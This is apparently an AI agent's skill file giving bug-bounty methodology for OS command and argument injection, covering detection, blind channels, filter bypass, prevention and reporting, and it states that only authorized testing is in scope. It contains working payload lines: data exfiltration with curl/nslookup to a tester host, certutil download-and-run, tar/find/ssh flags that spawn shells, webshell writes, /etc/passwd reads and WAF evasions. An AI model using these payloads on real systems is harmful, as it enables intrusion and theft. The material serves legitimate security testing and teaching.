---
name: os-command-injection
description: Use when user input may reach an OS shell or a command's argument list - a ping/traceroute/nslookup/whois tool, an image/PDF/video converter (ImageMagick/GraphicsMagick/Ghostscript/ffmpeg/ExifTool), an archive/backup feature (tar/zip/unzip), a feature wrapping a CLI tool (curl/git/ssh/wget/find), a filename/path from upload or FTP/HTTP, or any parameter that ends up in system()/exec/shell_exec/popen/child_process/ProcessBuilder. Covers detecting command injection (separators ; | & && || newline, inline $() and backticks) and distinguishing it from ARGUMENT injection (CWE-88: a value starting with - becomes a flag - gm -write, tar --checkpoint-action, curl -o, ssh -oProxyCommand, find -exec), blind exploitation (proportional time oracle, output redirection to webroot, out-of-band DNS/HTTP exfiltration), second-order/stored injection, image-delegate RCE (Ghostscript/ImageTragick), library sinks (Ruby Kernel#open pipe, Node exec vs execFile, PHP proc_open), filter/WAF bypass (IFS, brace/wildcard/quote/hex, best-fit), Windows cmd.exe/PowerShell specifics, prevention, and reporting. Research/methodology only: it does not send requests to live targets.
---

# OS Command Injection

Synthesized from ~15 writeups and references (the PortSwigger OS command injection topic + labs, the YesWeHack and Vaadata guides, PayloadsAllTheThings, HackTricks, the OWASP defense cheat sheet, the Vulnsy cheat sheet, and disclosed findings: Imgur's `gm convert` argument-injection RCE, Basecamp's ImageMagick/Ghostscript upload RCE (CVE-2017-8291), Ruby's Net::FTP `Kernel#open` pipe RCE (CVE-2017-17405), and Synack's blind-RCE-over-DNS on a Nortek eMerge door controller (CVE-2019-7256)). Every pattern traces to `sources.md`. Impact is almost always RCE, often unauthenticated.

**The one idea:** OS command injection happens when user input reaches the operating system shell, and it comes in two shapes. **(1) Command injection (CWE-77/78)** - you supply a shell *metacharacter* (`;`, `|`, `&`, `&&`, `||`, newline, `` ` ``, `$()`) that breaks out of the intended command and runs *your own new command*. **(2) Argument injection (CWE-88)** - the app escapes or avoids metacharacters, but your value *starts with `-` or `--`* and becomes an extra *flag* that bends a known binary into doing something dangerous (write a file, run a sub-program, load a library) - no shell break needed, and it works even through `execve`/`execFile` with no shell at all. The single clearest in-band tell is **`& echo <random> &` reflected in the response**; the clearest argument-injection tell is **metacharacters are escaped but a `-`-prefixed value is accepted**. Decide which shape you have, pick a channel to observe the result (reflected output/error, response *timing*, a file written to the webroot, or an out-of-band callback), then escalate.

**Scope rule:** methodology and guidance only. It does not fire requests at live targets. Real testing needs an authorized, in-scope program. "Confirming" command injection means running code on someone's server - the highest-impact web bug. Prove it with the smallest safe payload (`echo` a random token, a bounded `sleep`, a single DNS callback to your own host), never a reverse shell, data destruction, DoS (`ping -f`), or reading real user data outside an explicit engagement (see `../../CLAUDE.md`).

**Scope boundary:** this skill is OS/shell command execution. Input evaluated as **code in a language** (`eval`/`new Function`/`vm`, Python `eval`, Ruby `instance_eval`) is server-side code/template injection, cross-referenced to the `ssti` skill and server-side JS injection (adjacent). **SQL/NoSQL injection** are separate classes (their own skills). XXE-to-RCE and deserialization-to-RCE reach a shell by other routes (the `xxe` skill; deserialization is a future skill). Post-exploitation privilege escalation via SUID binaries is GTFOBins territory (noted, not covered).

## 1. Recognize it

Command injection is input that changes which *process* runs or what *arguments* it gets. Tells: a feature that is obviously a CLI wrapper (ping, DNS lookup, whois, convert, zip), `& echo <rand> &` appearing in output, a shell error (`/bin/sh: 1: ...`, `'x' is not recognized...`), a response delay matching an injected `sleep`, or a `-`-prefixed value accepted where a filename/URL was expected.

Detection probes (notes 01, 02, 05, 07):
- **In-band separators:** append `& echo h4x &`, `; echo h4x`, `| echo h4x`, `` `echo h4x` ``, `$(echo h4x)`. The token echoed back (or a `command not found` for the leftover) = injection. If inside quotes, close them first (`'`/`"`).
- **Blind time oracle (proportional):** `& ping -c 10 127.0.0.1 &` or `; sleep 10`. Then re-test with a *different* N (0 and 10, or 5 and 10) - the response time must track N. A single delay is not proof (note 19).
- **Argument-injection probe:** where a value feeds a known binary, send one starting with `-`/`--` (e.g. `--help`, `-version`) and watch for the binary's option behavior, or fingerprint it with a benign flag (append ` -rotate 90` to an image param, note 15).
- **OS/shell fingerprint:** `is not recognized` -> Windows cmd; `/bin/sh: 1:` -> Unix; `; echo ${BASH_VERSION:0:1}` -> 4/5 = bash.

## 2. Where it hides

Any input that reaches `system`/`exec`/`shell_exec`/`popen`/`os.system`/`subprocess(shell=True)`/`child_process.exec`/`Runtime.exec(String)`/`proc_open(string)`, or an argument list of a flag-bearing binary. Full catalog in `references/detection-and-contexts.md`.
- **Network tools:** ping, traceroute, nslookup/dig, whois, SNMP, "connectivity check" on routers/appliances (note 02, 19).
- **Media/document processors:** ImageMagick/GraphicsMagick/Ghostscript, ffmpeg, ExifTool, PDF/thumbnail generators, SVG rasterizers (notes 15, 16, 04).
- **Archive/backup:** tar, zip/unzip, 7z, mysqldump (notes 05, 07; CVE-2019-25224).
- **CLI wrappers:** curl/wget "website checker", git clone (CI/CD webhooks), ssh, find (notes 03, 07).
- **Filenames / paths** from upload, FTP/HTTP (`Kernel#open` pipe, note 18), or stored fields reused later (**second-order**, note 02/04).
- **CGI routers** (`/cgi-bin/x.cgi?topicurl=<handler>`), **network-device web/CLI** boundaries (note 04, 07).
- Top-25 likely params (note 04): cmd, exec, command, ping, query, jump, code, func, arg, option, process, read, run, etc.

## 3. Test methodology

Detect -> classify (command vs argument) -> pick a channel -> escalate.

1. **Detect** (§1): separators + a proportional time oracle + a `-`-prefixed probe. In a JSON/form app, also move the payload to other inputs (headers, cookies, filename) - the sink may be elsewhere.
2. **Command injection** (notes 01, 02, 03): break out and run a new command. In-band `& whoami &`; blind confirm with time; escalate by choosing the right channel (step 4).
3. **Argument injection** (notes 04, 05, 06, 07, 15): fingerprint the binary, then abuse a flag - `gm ... -write |cmd`, `tar --checkpoint=1 --checkpoint-action=exec=sh`, `curl -o /path/webshell`, `ssh -oProxyCommand=cmd`, `find ... -exec sh \;`, `wget --use-askpass=/evil`. Filename-as-flag works via upload. See `references/argument-injection.md`.
4. **Pick a channel for blind** (notes 01, 07, 19): **time** (proportional sleep - detection); **output redirect** to the webroot (`& whoami > /var/www/static/x.txt &` then GET it - in-band retrieval); **OOB DNS/HTTP exfil** (`nslookup \`whoami\`.<collab>` / `curl http://you/?d=$(id|base64 -w0)` - works when async/background/filtered). Proportional-time + conditional-`uname` + DNS-exfil is the canonical blind proof. See `references/blind-techniques.md`.
5. **Escalate** (notes 02, 16, 18, 19): minimal safe PoC first (echo/sleep/one DNS hit); content-driven delegate RCE (Ghostscript via image upload); library pipe sinks (`Kernel#open "|cmd"`); for real engagements a reverse shell / credential read - never outside scope.

## 4. Known bypass / evasion patterns

Summary; full list in `references/filter-waf-bypass-and-windows.md`.
- **No spaces:** `${IFS}` / `${IFS}$9`, `{cat,/etc/passwd}` (brace), `<` redirection, ANSI-C `$'\x20'`, tab `%09`.
- **Blocked keywords/paths:** wildcards `/???/??t /???/p??sw?`, quotes `w'h'o'am'i` / `wh""oami`, backticks `wh``oami`, `${HOME:0:1}` for `/`, hex `\x2f` via `echo -e`/`xxd`, base64 round-trip `bash<<<$(base64 -d<<<"aWQ=")`.
- **Separators filtered -> substitution:** `$(cmd)` survives backtick blocklists; `%0a` (newline) via CGI.
- **Escaping present:** if `&`/`|`/`;` are escaped, pivot to **argument injection** (`-`-flags) - escapeshellcmd blocks commands but not arguments; Java `Runtime.exec(String)` splits on whitespace.
- **Env smuggling:** `BASH_ENV=/dev/stdin bash <<<id` (bash `-c` + attacker env), Shellshock-class.
- **Windows:** `%COMSPEC% /c`, `powershell -enc <b64-utf16le>`, `& certutil -urlcache -split -f http://a/x.exe x.exe & x.exe`, random case `wHoAmi`; best-fit `%AD`->`-` (CVE-2024-4577 PHP-CGI).

## 5. Common false positives

- **A reflected input that looks like output** - confirm a real command ran (echo a random token and see it, or a proportional time delay), not just your string echoed back.
- **A single time delay** can be a slow network - require the delay to track the injected N (5->5s, 10->10s) before claiming injection (note 19).
- **A WAF 403 / "attack detected"** means filtered, not safe - try another input (header/cookie/filename) or an encoding.
- **Input used as a code expression** (`eval`, template `{{...}}`) is SSTI / code injection, a different class (cross-ref `ssti`). **SQL error** = SQLi, not command injection.
- **Argument injection with a harmless binary** may be info-only - confirm the flag actually reaches dangerous behavior (file write, sub-program exec), not just a usage message.
- **Async execution:** the command may run after the HTTP response returns - absence of a delay/output is not absence of the bug; use OOB (note 02, 04).

## 6. Reporting

Lead with proven impact, smallest safe PoC first. Full guidance in `references/prevention-tooling-and-reporting.md`.
- Show the **classify** step (command vs argument injection) and the **channel** (reflected output/error, proportional time, webroot file, or OOB callback) you used, with the exact request.
- Prove with the least-damaging payload: `echo` a unique token, a bounded `sleep` shown to be proportional, or a single DNS/HTTP callback to your own host carrying `whoami`. Not a reverse shell, not destruction, not DoS.
- State the **escalation + blast radius**: RCE as which user (`whoami` -> e.g. www-data/lighttpd), what it reaches (internal network, credential DB, cloud metadata). Name the binary/sink and OS/shell so triage can reproduce.
- Give the precise fix: don't shell out (native APIs); if unavoidable, **list-form `execve`** (Python `subprocess(..., shell=False)`, Node `execFile`, Java `ProcessBuilder`/`exec(String[])`, Go `exec.Command`, PHP `proc_open` array); **`--` end-of-options sentinel** before user positional args; **allowlist** values; `escapeshellarg` not `escapeshellcmd`; least privilege.

## 7. Sources

See `sources.md` for the full list (~15 writeups/references, with the extracted-note links).
